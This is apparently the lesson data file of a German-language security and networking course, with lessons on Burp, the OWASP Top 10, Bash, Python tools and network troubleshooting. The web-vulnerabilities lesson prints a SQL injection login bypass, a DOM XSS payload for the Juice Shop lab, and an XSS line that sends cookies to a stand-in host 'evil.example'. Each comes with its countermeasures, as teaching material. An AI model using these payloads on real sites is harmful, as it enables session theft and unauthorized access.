`,checks:[{after:"proxy",q:"Warum ist es eine Lücke, wenn nur der Browser die Eingabe prüft?",a:["Mit einem Proxy lässt sich die Anfrage nach der Prüfung ändern","Browser prüfen falsch","Ist es nicht"],c:0,why:"Alles, was den Browser verlässt, kann verändert werden. Der Server muss selbst prüfen."},{after:"intercept",q:"Was macht „Forward“ in Burp?",a:["Schickt die (geänderte) Anfrage weiter an den Server","Löscht die Anfrage","Speichert die Seite"],c:0,why:"Forward lässt die angehaltene Anfrage weiter, Drop verwirft sie."},{after:"repeater",q:"Du änderst /rest/basket/6 auf /rest/basket/1 und siehst einen fremden Warenkorb. Wie heißt diese Lücke?",a:["IDOR / Broken Access Control","SQL-Injection","XSS"],c:0,why:"Der Server prüft nicht, ob das angefragte Objekt dir gehört."}],quiz:[{q:"Was ist Burp Suite im Kern?",a:["Ein Virenscanner","Ein Proxy, der HTTP-Verkehr abfangen und verändern kann","Ein Passwort-Manager","Ein Webserver"],c:1,why:"Burp sitzt zwischen Browser und Server."},{q:"Wozu dient der Repeater?",a:["Eine Anfrage verändern und beliebig oft erneut senden","Seiten automatisch neu laden","Pakete auf der Leitung mitschneiden","Passwörter speichern"],c:0,why:"Ideal, um auszuprobieren, wie der Server auf veränderte Eingaben reagiert."},{q:"Wie verhindert man IDOR?",a:["IDs verstecken","Bei jeder Anfrage auf dem Server prüfen, ob das Objekt dem Nutzer gehört","Nur HTTPS nutzen","Den Browser-Cache leeren"],c:1,why:"Zufällige IDs erschweren das Raten nur. Die Berechtigungsprüfung auf dem Server ist der echte Schutz."},{q:"Wie heißt die kostenlose Open-Source-Alternative zu Burp?",a:["Wireshark","OWASP ZAP","Nmap","Metasploit"],c:1,why:"ZAP (Zed Attack Proxy) ist ebenfalls ein abfangender Proxy."}]},{id:"web-vulns",level:"security",icon:"💉",color:"#8b7bff",minutes:15,title:"Die häufigsten Web-Lücken",summary:"SQL-Injection, XSS und Broken Access Control verstehen, selbst ausprobieren und richtig verhindern.",body:`
<h2 id="top10">Die OWASP Top 10</h2>
<p>Die <strong>OWASP Top 10</strong> ist die bekannteste Liste der häufigsten Web-Risiken. In der Ausgabe von 2021 stehen ganz oben <strong>Broken Access Control</strong>, <strong>Cryptographic Failures</strong> und <strong>Injection</strong>. Drei Lücken-Arten begegnen dir dabei immer wieder – die schauen wir uns an.</p>
${n("Fast alle Web-Lücken haben dieselbe Ursache: Die Anwendung vertraut etwas, das der Nutzer kontrolliert. Einer Eingabe, einer ID, einem Cookie.")}

<h2 id="sqli">SQL-Injection</h2>
<p>Viele Apps bauen Datenbank-Abfragen, indem sie die Eingabe einfach in einen Text einsetzen:</p>
<pre class="code">"SELECT * FROM users WHERE email = '" + email + "' AND password = '" + pass + "'"</pre>
<p>Tippt jemand als E-Mail <code>' OR 1=1--</code>, wird daraus:</p>
<pre class="code">SELECT * FROM users WHERE email = '' OR 1=1<span class="c">--' AND password = '...'</span></pre>
<p>Das <code>'</code> beendet den Text, <code>OR 1=1</code> ist immer wahr, und <code>--</code> macht den Rest (die Passwort-Prüfung) zum Kommentar. Ergebnis: alle Benutzer, und die App loggt dich als den ersten ein – oft den Admin. Probier es:</p>
<div data-widget="sqli"></div>
<p><strong>Schutz:</strong> <em>Prepared Statements</em> (parametrisierte Abfragen). Die Abfrage und die Daten werden getrennt an die Datenbank geschickt, die Eingabe kann nie zu SQL-Code werden. Schalte es oben im Labor ein.</p>

<h2 id="xss">Cross-Site Scripting (XSS)</h2>
<p>Bei XSS schmuggelt ein Angreifer JavaScript in eine Seite, das dann im Browser <em>anderer</em> Nutzer läuft. Beispiel: Ein Kommentarfeld speichert die Eingabe und zeigt sie ungefiltert an. Der Angreifer kommentiert:</p>
<pre class="code">&lt;img src=x onerror="fetch('https://evil.example/?c='+document.cookie)"&gt;</pre>
<p>Jeder, der die Seite öffnet, schickt seine Cookies an den Angreifer (siehe Lektion „Cookies, Sessions &amp; Login“).</p>
<ul>
<li><strong>Schutz 1:</strong> Ausgaben immer <em>kodieren</em>: <code>&lt;</code> wird zu <code>&amp;lt;</code>, dann ist es nur noch Text. Moderne Frameworks (React, Vue, Angular) machen das automatisch.</li>
<li><strong>Schutz 2:</strong> <code>HttpOnly</code>-Cookies, damit Skripte die Session nicht lesen können.</li>
<li><strong>Schutz 3:</strong> eine <em>Content Security Policy</em> (CSP), die nur Skripte von erlaubten Quellen zulässt.</li>
</ul>

<h2 id="access">Broken Access Control</h2>
<p>Die häufigste Lücke überhaupt: Der Server prüft nicht, ob du etwas darfst. Beispiele: <code>/rest/basket/1</code> zeigt jeden Warenkorb (IDOR, siehe Burp-Lektion), <code>/admin</code> ist nur im Menü versteckt, aber nicht geschützt, oder ein normaler Nutzer kann per Anfrage <code>"role":"admin"</code> mitschicken.</p>
${r("„Den Link sieht ja keiner“ ist kein Schutz. Angreifer lesen den JavaScript-Code, raten URLs und probieren IDs durch. Jede Anfrage muss auf dem Server auf Berechtigung geprüft werden.")}

<h2 id="juice">Im Juice Shop ausprobieren</h2>
<p>Mit deinem Labor aus der vorletzten Lektion kannst du das alles in echt üben. Die passenden Herausforderungen im Score-Board:</p>
${i("vulns",["<b>Login Admin:</b> Log dich mit SQL-Injection im E-Mail-Feld als Admin ein",'<b>DOM XSS:</b> Bring die Suche dazu, <code>&lt;iframe src="javascript:alert(&#96;xss&#96;)"&gt;</code> auszuführen',"<b>View Basket:</b> Sieh dir den Warenkorb eines anderen Kunden an","<b>Admin Section:</b> Finde die versteckte Admin-Seite"])}

${e("Die anderen Plätze der Top 10",`
<p>Kurz zusammengefasst: <strong>Cryptographic Failures</strong> (unverschlüsselte Daten, schwache Hashes), <strong>Insecure Design</strong> (Sicherheit gar nicht mitgedacht), <strong>Security Misconfiguration</strong> (Standardpasswörter, offene Admin-Panels, ausführliche Fehlermeldungen), <strong>Vulnerable and Outdated Components</strong> (alte Bibliotheken mit bekannten Lücken), <strong>Identification and Authentication Failures</strong> (kein Schutz vor Passwort-Raten, schwache Sessions), <strong>Software and Data Integrity Failures</strong>, <strong>Logging and Monitoring Failures</strong> (Angriffe bleiben unbemerkt) und <strong>SSRF</strong> (der Server lässt sich dazu bringen, interne Adressen abzurufen).</p>`)}
`,checks:[{after:"top10",q:"Was ist die gemeinsame Ursache fast aller Web-Lücken?",a:["Die App vertraut Daten, die der Nutzer kontrolliert","Zu langsame Server","Fehlendes HTTPS"],c:0,why:"Eingaben, IDs und Cookies kommen vom Nutzer und müssen auf dem Server geprüft werden."},{after:"sqli",q:"Was verhindert SQL-Injection zuverlässig?",a:["Prepared Statements","Ein langes Passwort","HTTPS"],c:0,why:"Bei parametrisierten Abfragen bleibt die Eingabe immer Daten und wird nie als SQL ausgeführt."},{after:"xss",q:"Wo läuft bei XSS der eingeschleuste Code?",a:["Im Browser der Opfer","Auf dem Datenbankserver","Im Router"],c:0,why:"XSS greift die Nutzer einer Seite an, nicht direkt den Server."},{after:"access",q:"Die Admin-Seite ist nur aus dem Menü entfernt. Ist sie geschützt?",a:["Nein, wer die URL kennt oder rät, kommt hin","Ja, ohne Link findet sie niemand","Ja, wegen HTTPS"],c:0,why:"Verstecken ist kein Schutz. Der Server muss jede Anfrage auf Berechtigung prüfen."}],quiz:[{q:"Wofür steht das `--` in `' OR 1=1--`?",a:["Es macht den Rest der SQL-Abfrage zum Kommentar","Es subtrahiert 1","Es beendet die Verbindung","Es ist ein Tippfehler"],c:0,why:"In SQL beginnt -- einen Kommentar. So fällt die Passwort-Prüfung weg."},{q:"Welche Maßnahme hilft gegen XSS?",a:["Ausgaben kodieren und eine Content Security Policy setzen","Prepared Statements","Längere Session-IDs","Port 443 sperren"],c:0,why:"Kodierte Ausgaben werden als Text angezeigt statt als Code ausgeführt; CSP begrenzt erlaubte Skripte."},{q:"Welche Lücke steht in den OWASP Top 10 (2021) auf Platz 1?",a:["SQL-Injection","Broken Access Control","XSS","DDoS"],c:1,why:"Fehlende oder falsche Berechtigungsprüfungen sind am weitesten verbreitet."},{q:"Eine Fehlermeldung zeigt dem Nutzer „SQL syntax error near ...“. Warum ist das schlecht?",a:["Sie verrät, dass die Eingabe ins SQL gelangt","Sie sieht unprofessionell aus, sonst nichts","Sie macht die Seite langsamer","Ist nicht schlecht"],c:0,why:"Detaillierte Fehler sind eine Sicherheits-Fehlkonfiguration und helfen Angreifern."}]}],o=[{id:"bash-scripts",level:"linux",icon:"📜",color:"#ffd166",minutes:14,title:"Bash-Skripte: Befehle automatisieren",summary:"Aus einzelnen Befehlen werden Skripte: Variablen, Argumente, Bedingungen, Schleifen – und ein Log-Auswerter.",body:`
<h2 id="why">Warum Skripte?</h2>
<p>Alles, was du in der Shell zweimal tippst, kannst du in eine Datei schreiben und mit einem Befehl wiederholen. Ein <strong>Bash-Skript</strong> ist genau das: eine Textdatei voller Befehle, die nacheinander ausgeführt werden. Admins und Security-Leute nutzen sie täglich für Backups, Log-Auswertungen und Checks.</p>
${n("Ein Skript ist ein Kochrezept: Statt jedes Mal zu überlegen, was als Nächstes kommt, folgst du den aufgeschriebenen Schritten – und jemand anderes kann es genauso nachkochen.")}

<h2 id="first">Dein erstes Skript</h2>
<pre class="code"><span class="c">#!/bin/bash</span>
<span class="c"># report.sh – zählt Fehler im Log</span>
echo "Fehler heute:"
grep -c ERROR /var/log/app.log</pre>
<ul>
<li>Die erste Zeile <code>#!/bin/bash</code> (<em>Shebang</em>) sagt dem System, welches Programm das Skript ausführt.</li>
<li><code>chmod +x report.sh</code> macht es ausführbar (siehe Lektion „Rechte, sudo &amp; Pakete“).</li>
<li><code>./report.sh</code> startet es. Das <code>./</code> heißt „hier im aktuellen Ordner“.</li>
</ul>

<h2 id="vars">Variablen und Argumente</h2>
<pre class="code">NAME="Ada"                 <span class="c"># kein Leerzeichen um das =</span>
echo "Hallo $NAME"
LOG=/var/log/nginx/access.log
echo "Zeilen: $(wc -l &lt; $LOG)"   <span class="c"># $( ) setzt die Ausgabe eines Befehls ein</span>

echo "Erstes Argument: $1"  <span class="c"># ./skript.sh Ada  →  $1 = Ada</span></pre>
<p><code>$1</code>, <code>$2</code> … sind die Argumente, die du beim Start mitgibst. So wird ein Skript wiederverwendbar: <code>./check.sh 192.168.1.1</code>.</p>

<h2 id="logic">Bedingungen und Schleifen</h2>
<pre class="code">if [ -z "$1" ]; then         <span class="c"># -z: ist leer?</span>
  echo "Benutzung: $0 &lt;logdatei&gt;"
  exit 1
fi

for ip in 192.168.1.1 192.168.1.20 8.8.8.8; do
  if ping -c 1 -W 1 "$ip" &gt; /dev/null; then
    echo "$ip erreichbar"
  else
    echo "$ip antwortet nicht"
  fi
done</pre>
${t("Jeder Befehl hat einen <strong>Exit-Code</strong>: 0 heißt Erfolg, alles andere Fehler. <code>if</code> prüft genau diesen Code – deshalb funktioniert <code>if ping …</code> direkt.")}

<h2 id="lab">Übung im Terminal</h2>
<p>Werte ein Webserver-Log aus und schreib dein erstes eigenes Skript – im simulierten Ubuntu:</p>
<div data-widget="shell" data-set="bash"></div>
${r("Skripte aus dem Internet erst lesen, dann ausführen. Besonders <code>curl … | bash</code> führt fremden Code mit deinen Rechten aus.")}

${e("Gute Gewohnheiten für robuste Skripte",`
<p>Schreib <code>set -euo pipefail</code> unter die Shebang-Zeile: Das Skript bricht dann bei Fehlern ab (<code>-e</code>), bei unbekannten Variablen (<code>-u</code>) und wenn ein Teil einer Pipe scheitert. Setz Variablen immer in Anführungszeichen (<code>"$1"</code>), sonst zerbrechen Dateinamen mit Leerzeichen. Und prüf deine Skripte mit <strong>shellcheck</strong> – das Tool findet typische Fehler automatisch.</p>`)}
`,checks:[{after:"first",q:"Wozu dient die Zeile #!/bin/bash am Anfang?",a:["Sie legt fest, welches Programm das Skript ausführt","Sie ist ein normaler Kommentar ohne Wirkung","Sie macht das Skript ausführbar"],c:0,why:"Die Shebang-Zeile wählt den Interpreter. Ausführbar macht erst chmod +x."},{after:"vars",q:"Du startest ./scan.sh 10.0.0.1. Was steht in $1?",a:["10.0.0.1","./scan.sh","Nichts"],c:0,why:"$1 ist das erste Argument; $0 wäre der Name des Skripts."},{after:"logic",q:"Welcher Exit-Code bedeutet Erfolg?",a:["0","1","255"],c:0,why:"In der Shell ist 0 Erfolg, jede andere Zahl ein Fehler."}],quiz:[{q:'Warum schlägt NAME = "Ada" fehl?',a:["In Bash darf um das = kein Leerzeichen stehen","Namen müssen kleingeschrieben sein","Anführungszeichen sind verboten","Es schlägt nicht fehl"],c:0,why:"Mit Leerzeichen hält Bash NAME für einen Befehl."},{q:"Was macht $(wc -l < datei)?",a:["Setzt die Ausgabe des Befehls an dieser Stelle ein","Löscht die Datei","Startet eine Schleife","Kommentiert die Zeile aus"],c:0,why:"Command Substitution: Die Ausgabe wird Teil des Textes."},{q:"Was bewirkt set -e in einem Skript?",a:["Das Skript bricht beim ersten Fehler ab","Es aktiviert Farben","Es macht das Skript schneller","Es setzt eine Variable e"],c:0,why:"Sonst läuft ein Skript nach einem Fehler einfach weiter – oft mit bösen Folgen."},{q:"Warum ist curl https://… | bash riskant?",a:["Es führt fremden Code ungeprüft mit deinen Rechten aus","curl ist veraltet","Es funktioniert nur unter Windows","Es ist nicht riskant"],c:0,why:"Erst herunterladen und lesen, dann ausführen."}]},{id:"python-basics",level:"automation",icon:"🐍",color:"#7ee787",minutes:15,title:"Python-Grundlagen",summary:"Variablen, Listen, Schleifen und Funktionen – mit echtem Python direkt hier im Browser.",body:`
<h2 id="why">Warum Python?</h2>
<p>Bash ist super für kurze Befehlsketten. Sobald du Daten verarbeiten, rechnen oder Bedingungen verschachteln willst, wird es mühsam. <strong>Python</strong> liest sich fast wie Englisch, läuft überall und ist die Standardsprache für Automatisierung, Security-Tools und Datenanalyse.</p>
${s({win:'<p>Installiere Python von <a href="https://www.python.org/downloads/" target="_blank" rel="noopener">python.org</a> und setz beim Installer den Haken <b>„Add python.exe to PATH“</b>. Dann in PowerShell: <code>python --version</code>.</p>',mac:"<p>Im Terminal <code>python3 --version</code> eingeben – macOS bietet dann an, die Entwicklerwerkzeuge samt Python zu installieren. Alternativ <code>brew install python</code>.</p>",linux:"<p>Ubuntu bringt Python 3 schon mit: <code>python3 --version</code>. Für Zusatzpakete: <code>sudo apt install python3-pip python3-venv</code>.</p>"})}
${t("Für diese Lektion brauchst du nichts zu installieren: Die Code-Felder unten führen echtes Python in deinem Browser aus.")}

<h2 id="vars">Variablen und Ausgabe</h2>
<p>Eine Variable ist ein Name für einen Wert. Mit einem <em>f-String</em> (<code>f"…{name}…"</code>) baust du Werte in Text ein:</p>
<div data-widget="python" data-task="vars"></div>

<h2 id="loops">Listen und Schleifen</h2>
<p>Eine <strong>Liste</strong> sammelt viele Werte: <code>["ok", "fail"]</code>. Mit <code>for x in liste:</code> gehst du sie Element für Element durch. Wichtig: Python erkennt Blöcke an der <strong>Einrückung</strong> (4 Leerzeichen), nicht an Klammern.</p>
<div data-widget="python" data-task="loop"></div>

<h2 id="func">Funktionen</h2>
<p>Eine <strong>Funktion</strong> fasst Code unter einem Namen zusammen, nimmt Werte entgegen und gibt ein Ergebnis zurück (<code>return</code>). Text hat praktische Methoden wie <code>.startswith()</code>, <code>.split()</code> und <code>.lower()</code>.</p>
<div data-widget="python" data-task="func"></div>
${n("Eine Funktion ist wie ein Küchengerät: Zutaten rein (Parameter), Knopf drücken, Ergebnis raus (return). Wie es innen funktioniert, musst du beim Benutzen nicht wissen.")}

${e("Dictionaries: Werte nach Namen nachschlagen",`
<p>Neben Listen ist das <strong>Dictionary</strong> der wichtigste Datentyp: <code>ports = {"ssh": 22, "http": 80}</code>. Mit <code>ports["ssh"]</code> holst du 22. Perfekt zum Zählen: <code>zaehler[ip] = zaehler.get(ip, 0) + 1</code> – genau das brauchst du in der nächsten Lektion.</p>`)}
`,checks:[{after:"vars",q:'Was gibt print(f"Port {p}") aus, wenn p = 22?',a:["Port 22","Port {p}",'f"Port 22"'],c:0,why:"Im f-String wird {p} durch den Wert der Variable ersetzt."},{after:"loops",q:"Woran erkennt Python, welche Zeilen zur Schleife gehören?",a:["An der Einrückung","An geschweiften Klammern","An einem Semikolon"],c:0,why:"Eingerückte Zeilen nach dem Doppelpunkt bilden den Block."},{after:"func",q:"Was macht return in einer Funktion?",a:["Gibt ein Ergebnis an den Aufrufer zurück","Gibt Text auf dem Bildschirm aus","Startet die Funktion neu"],c:0,why:"print zeigt etwas an; return liefert einen Wert zum Weiterrechnen."}],quiz:[{q:'Welcher Typ ist ["a", "b", "c"]?',a:["Liste","Dictionary","String","Zahl"],c:0,why:"Eckige Klammern bilden eine Liste."},{q:'Was liefert "10.0.0.5".split(".")?',a:['["10", "0", "0", "5"]',"10005",'"10 0 0 5"',"Einen Fehler"],c:0,why:"split zerlegt Text am Trennzeichen in eine Liste."},{q:'Was ergibt len(["ok", "fail", "fail"])?',a:["3","2",'"fail"',"0"],c:0,why:"len zählt die Elemente."},{q:"Was passiert bei for x in range(3): print(x)?",a:["Es gibt 0, 1, 2 aus","Es gibt 1, 2, 3 aus","Es gibt 3 aus","Endlosschleife"],c:0,why:"range(3) zählt von 0 bis 2."}]},{id:"python-net",level:"automation",icon:"🔎",color:"#7ee787",minutes:16,title:"Python-Projekte: Logs, Ports, Berichte",summary:"Drei kleine Security-Werkzeuge: einen Log-Auswerter, einen Port-Checker für dein Labor und einen Bericht.",body:`
<h2 id="logs">Projekt 1: Angreifer im Log finden</h2>
<p>In der Lektion „Logs durchsuchen mit grep“ hast du fehlgeschlagene SSH-Logins mit grep gezählt. Mit Python bekommst du eine Tabelle pro IP-Adresse – die Grundlage für Werkzeuge wie <em>fail2ban</em>, das Angreifer automatisch sperrt.</p>
<div data-widget="python" data-task="logparse"></div>
${s({win:"<p>Auf Windows stehen Anmeldeversuche nicht in einer Textdatei, sondern in der Ereignisanzeige (Security-Log, Ereignis-ID 4625). Übe deshalb in deiner Ubuntu-VM mit <code>/var/log/auth.log</code>.</p>",mac:"<p>macOS schreibt Logs in ein eigenes Format (<code>log show</code>). Übe am besten in deiner Ubuntu-VM mit <code>/var/log/auth.log</code>.</p>",linux:'<p>Echtes Log einlesen: <code>LOG = open("/var/log/auth.log").read()</code> – dafür brauchst du <code>sudo python3 skript.py</code>, weil nur root das Log lesen darf.</p>'})}

<h2 id="ports">Projekt 2: Port-Checker</h2>
<p>Ein Port-Scanner probiert, ob er eine TCP-Verbindung zu einem Port aufbauen kann (siehe „TCP &amp; UDP“). Im Browser darf Python keine echten Verbindungen öffnen, deshalb gibt es hier eine simulierte Labor-VM:</p>
<div data-widget="python" data-task="ports"></div>
<p>Auf deinem Computer sieht die echte <code>check_port</code>-Funktion so aus:</p>
<pre class="code">import socket

def check_port(host, port):
    s = socket.socket()
    s.settimeout(0.5)
    ok = s.connect_ex((host, port)) == 0   <span class="c"># 0 = Verbindung klappt</span>
    s.close()
    return ok</pre>
${r("Scanne nur Geräte, die dir gehören – deine VM, deinen eigenen Router. Fremde Netze zu scannen kann strafbar sein und wird oft als Angriff gewertet. Siehe „Legal hacken: dein eigenes Labor“.")}

<h2 id="report">Projekt 3: Ein Bericht</h2>
<p>Werkzeuge sind nur so gut wie ihre Ausgabe. <code>collections.Counter</code> zählt für dich und kennt mit <code>most_common()</code> die häufigsten Einträge:</p>
<div data-widget="python" data-task="report"></div>
${t('Als Nächstes könntest du den Bericht in eine Datei schreiben (<code>open("bericht.txt", "w").write(...)</code>) und das Skript per <code>cron</code> jeden Morgen laufen lassen.')}

<h2 id="next">Auf deinem eigenen Rechner</h2>
${i("python-local",["Python lokal installiert und <code>python3 --version</code> ausgeführt","Den Log-Auswerter als <code>logscan.py</code> gespeichert und in der VM mit dem echten auth.log gestartet","Den Port-Checker gegen deine eigene VM laufen lassen","Eines der Projekte erweitert (z. B. Bericht als Datei, Ports als Argument)"])}

${e("Weiter mit Bibliotheken",`
<p>Pythons Stärke sind Bibliotheken: <strong>requests</strong> für HTTP-Anfragen (z. B. eigene Tests gegen den Juice Shop), <strong>scapy</strong> zum Bauen und Lesen eigener Pakete, <strong>ipaddress</strong> (eingebaut) zum Rechnen mit Subnetzen. Installiert wird mit <code>pip install requests</code> – am besten in einer virtuellen Umgebung: <code>python3 -m venv .venv</code>.</p>`)}
`,checks:[{after:"logs",q:"Was macht fails[ip] = fails.get(ip, 0) + 1?",a:["Zählt die IP um eins hoch, auch wenn sie neu ist","Löscht die IP","Setzt den Zähler auf 1 zurück"],c:0,why:"get liefert 0, wenn die IP noch nicht im Dictionary steht."},{after:"ports",q:"Wen darfst du mit deinem Port-Checker scannen?",a:["Nur eigene Geräte oder mit Erlaubnis","Jede öffentliche IP","Die Schul-Website"],c:0,why:"Fremde Systeme zu scannen kann strafbar sein."},{after:"report",q:'Was liefert Counter(["a","b","a"]).most_common(1)?',a:['[("a", 2)]','["a"]',"2"],c:0,why:"most_common(n) gibt die n häufigsten Paare (Wert, Anzahl) zurück."}],quiz:[{q:"Was bedeutet connect_ex(...) == 0 beim Port-Check?",a:["Die TCP-Verbindung kam zustande – der Port ist offen","Der Port ist geschlossen","Der Host existiert nicht","Ein Timeout"],c:0,why:"connect_ex gibt 0 bei Erfolg zurück, sonst einen Fehlercode."},{q:"Warum braucht das Lesen von /var/log/auth.log sudo?",a:["Nur root darf das Log lesen","Python braucht immer sudo","Die Datei ist verschlüsselt","Es braucht kein sudo"],c:0,why:"Logs mit Anmeldedaten sind aus gutem Grund geschützt."},{q:"Wozu dient python3 -m venv .venv?",a:["Eine eigene Umgebung für Pakete eines Projekts anlegen","Ein VPN starten","Python deinstallieren","Den Code verschlüsseln"],c:0,why:"So kommen sich Pakete verschiedener Projekte nicht in die Quere."},{q:"Welches Tool sperrt Angreifer automatisch anhand von Logs?",a:["fail2ban","Wireshark","Burp","grep"],c:0,why:"fail2ban liest Logs und blockiert IPs mit zu vielen Fehlversuchen per Firewall."}]}],h=[{id:"troubleshooting",level:"pro",icon:"🩺",color:"#5cf2c2",minutes:15,title:"Fehlersuche wie ein Profi",summary:"ping, traceroute, dig, curl & Co.: jedes Netzwerkproblem in einem echten Terminal diagnostizieren.",body:`
<h2 id="method">Eine Methode, kein Raten</h2>
<p>Wenn „das Internet kaputt ist“, starten Profis nicht wahllos Geräte neu. Sie gehen den Stapel <strong>von unten nach oben</strong> durch und stellen pro Schicht eine Frage. Die erste Schicht, die versagt, ist der Ort des Problems.</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Frage</th><th>Schicht</th><th>Werkzeug</th></tr>
<tr><td>Bin ich verbunden und habe ich eine IP-Adresse?</td><td>1–3</td><td><code>ip addr</code> / <code>ipconfig</code></td></tr>
<tr><td>Erreiche ich mein Gateway?</td><td>2–3</td><td><code>ping 192.168.1.1</code>, <code>arp -a</code></td></tr>
<tr><td>Erreiche ich das Internet per IP?</td><td>3</td><td><code>ping 1.1.1.1</code>, <code>traceroute</code></td></tr>
<tr><td>Werden Namen aufgelöst?</td><td>7 (DNS)</td><td><code>dig</code>, <code>nslookup</code></td></tr>
<tr><td>Antwortet der Dienst?</td><td>4–7</td><td><code>nc -zv host 443</code>, <code>curl -I</code></td></tr>
</table></div>
${n("Eine Ärztin prüft erst den Puls, dann die Atmung, dann das konkrete Symptom. „1.1.1.1 per ping erreichbar, aber google.com nicht“ ist ein Symptom, das direkt auf DNS zeigt.")}

<h2 id="terminal">Dein Terminal</h2>
<p>Das ist ein simulierter Linux-Laptop in einem Heimnetz. Probier die Missionen rechts aus; tippe <code>help</code> für alle Befehle. Mit <kbd>↑</kbd> holst du frühere Befehle zurück, mit <kbd>Tab</kbd> vervollständigst du.</p>
<div data-widget="terminal"></div>

<h2 id="reading">Die Ausgabe lesen</h2>
<ul>
<li><strong>ping</strong>: <code>time=</code> ist die Rundlaufzeit, <code>ttl=</code> die verbleibende TTL. Ein Startwert von 64 (Linux/macOS) oder 128 (Windows) minus die Hops verrät ungefähr, wie weit der Host entfernt ist.</li>
<li><strong>traceroute</strong>: <code>* * *</code> heißt nicht immer kaputt; viele Router beantworten Proben einfach nicht. Sorgen machen musst du dir nur, wenn das Ziel selbst nicht antwortet.</li>
<li><strong>dig</strong>: achte auf <code>status: NOERROR</code> vs. <code>NXDOMAIN</code> (den Namen gibt es nicht) vs. <code>SERVFAIL</code> (der Resolver bekam keine Antwort).</li>
<li><strong>curl -I</strong>: zeigt HTTP-Status und Header, ohne den Seiteninhalt zu laden.</li>
</ul>
<p>Für DNS-Fälle zum Knobeln: <a href="#/play/dnsdet">DNS-Detektiv</a>.</p>

${e("Paketmitschnitt: tcpdump und Wireshark",`
<p>Reichen die Werkzeuge oben nicht, schau dir die Pakete selbst an. <code>tcpdump</code> schneidet auf der Kommandozeile mit:</p>
<pre class="code"><span class="k">$</span> sudo tcpdump -i eth0 -n 'tcp port 443 and host 93.184.215.14'
<span class="c">12:00:01.000 IP 192.168.1.42.51514 > 93.184.215.14.443: Flags [S], seq 1</span>
<span class="c">12:00:01.018 IP 93.184.215.14.443 > 192.168.1.42.51514: Flags [S.], seq 9, ack 2</span>
<span class="c">12:00:01.018 IP 192.168.1.42.51514 > 93.184.215.14.443: Flags [.], ack 10</span></pre>
<p>Da ist der Drei-Wege-Handshake: <code>[S]</code> SYN, <code>[S.]</code> SYN-ACK, <code>[.]</code> ACK. <strong>Wireshark</strong> öffnet dieselben Mitschnitte in einer Oberfläche und entschlüsselt Hunderte Protokolle Schicht für Schicht – das beste Werkzeug, um Netzwerktechnik zu lernen.</p>`)}
${e("MTU-Probleme: kleine Seiten laden, große hängen",`
<p>Ein klassisches Rätsel: SSH-Logins gehen, kleine Seiten laden, aber große Downloads hängen. Oft senkt ein Tunnel (VPN, PPPoE) die Pfad-<strong>MTU</strong>, und eine Firewall blockt die ICMP-Meldungen „Fragmentation Needed“, auf die <strong>Path-MTU-Discovery</strong> angewiesen ist. Große Pakete verschwinden lautlos – ein „schwarzes Loch“. Testen mit <code>ping -M do -s 1472 host</code> (1472 + 28 Byte Header = 1500). Lösung: ICMP erlauben oder die TCP-MSS auf dem Router begrenzen.</p>`)}
`,checks:[{after:"method",q:"Wie finden Profis einen Netzwerkfehler?",a:["Schichten von unten nach oben prüfen; die erste fehlerhafte ist das Problem","Alles neu starten","Mit dem Browser anfangen"],c:0,why:"Verbindung, Gateway, Internet per IP, DNS, Dienst: eine Frage pro Schicht."},{after:"reading",q:"traceroute zeigt bei einem Hop * * *, das Ziel antwortet aber. Ist etwas kaputt?",a:["Ja, der Router ist ausgefallen","Wahrscheinlich nicht: Viele Router ignorieren Testpakete","Ja, DNS ist kaputt"],c:1,why:"Sorgen muss man sich erst machen, wenn das Ziel selbst nicht antwortet."}],quiz:[{q:"Du erreichst 1.1.1.1 per ping, aber nicht example.com. Was ist am wahrscheinlichsten kaputt?",a:["Das Kabel","DNS","TCP","Das Default-Gateway"],c:1,why:"Eine IP zu erreichen beweist, dass Routing funktioniert; scheitert es beim Namen, deutet das auf die Namensauflösung."},{q:"Ein Linux-Host antwortet mit ttl=57. Wie viele Hops ist er ungefähr entfernt?",a:["57","7","64","121"],c:1,why:"Linux startet bei 64; 64 − 57 = 7 Router haben sie verringert."},{q:"Was bedeutet dig-Status NXDOMAIN?",a:["Server abgestürzt","Den Domainnamen gibt es nicht","Zeitüberschreitung","Die Antwort ist gecacht"],c:1,why:"NXDOMAIN = Non-eXistent DOMAIN, ein autoritatives „diesen Namen gibt es nicht“."}]},{id:"scale",level:"pro",icon:"⚖️",color:"#ffd166",minutes:12,title:"Lastverteilung, CDNs & Skalierung",summary:"Wie die größten Seiten Milliarden bedienen: Loadbalancer, Health Checks, Caching und Edge-Netze.",body:`
<h2 id="one-server">Ein Server reicht nie</h2>
<p>Ein einzelner Server ist ein einzelner Ausfallpunkt – und hat eine Kapazitätsgrenze. Große Dienste verteilen Verkehr auf viele gleiche Server hinter einem <strong>Loadbalancer</strong> (LB). Clients verbinden sich mit einer Adresse (einer <em>virtuellen IP</em>), und der LB wählt für jede Verbindung oder Anfrage ein gesundes Backend.</p>
${n("Ein Loadbalancer ist die Empfangsperson in einem vollen Restaurant. Statt alle Gäste zum ersten Kellner zu schicken, setzt sie jede Gruppe zu dem, der gerade frei ist – und setzt niemanden mehr an einen Tisch, dessen Kellner sich krankgemeldet hat.")}

<h2 id="algorithms">Verteilungsverfahren</h2>
<ul>
<li><strong>Round Robin</strong>: 1, 2, 3, 1, 2, 3 … Einfach, ignoriert aber, wie ausgelastet jeder Server ist.</li>
<li><strong>Gewichtet</strong>: Größere Server bekommen anteilig mehr.</li>
<li><strong>Least Connections</strong>: an den mit den wenigsten aktiven Anfragen – passt sich an langsame Server an.</li>
<li><strong>Hash (IP oder Cookie)</strong>: Derselbe Client landet immer beim selben Server („Sticky Sessions“).</li>
</ul>
<p>Starte den Simulator. Mach dann Server B langsam und vergleiche Round Robin mit Least Connections. Schalte einen Server ab und sieh, wie die <strong>Health Checks</strong> ihn aus der Rotation nehmen.</p>
<div data-widget="loadbalancer"></div>

<h2 id="l4-l7">Schicht 4 vs. Schicht 7</h2>
<p>Ein <strong>L4</strong>-Loadbalancer schaut nur auf IPs und Ports – rasend schnell und protokollunabhängig. Ein <strong>L7</strong>-Loadbalancer (Reverse Proxy) versteht HTTP: Er kann <code>/api</code> an einen Pool und <code>/images</code> an einen anderen schicken, TLS terminieren, Header hinzufügen und fehlgeschlagene Anfragen wiederholen. Die meisten Websites nutzen beides: L4 am Rand, L7 dahinter.</p>

<h2 id="cdn">CDNs: Inhalte näher bringen</h2>
